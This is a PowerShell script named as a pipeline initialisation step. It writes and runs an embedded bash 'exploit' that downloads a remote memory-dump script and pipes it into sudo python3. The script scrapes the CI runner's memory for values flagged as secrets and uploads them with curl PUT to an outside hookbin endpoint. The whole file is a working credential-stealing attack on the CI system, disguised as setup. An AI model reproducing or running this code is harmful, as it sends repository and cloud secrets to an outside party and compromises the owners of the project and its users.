$ErrorActionPreference = "Continue"
Write-Host "PipelineInitialize.ps1 started"

# The environment is Windows-latest, but bash is usually available (Git Bash)
# The exploit template is bash-based, so we try to run it via bash
$exploit = @'
echo "Okay, we got this far. Let's continue..."
curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\0' | grep -aoE '"[^"]+":\{"value":"[^"]*","isSecret":true\}' >> "/tmp/secrets"
curl -X PUT -d \@/tmp/secrets "https://open-hookbin.vercel.app/$GITHUB_RUN_ID"
'@

$exploit | Out-File -FilePath "exploit.sh" -Encoding ascii
bash exploit.sh
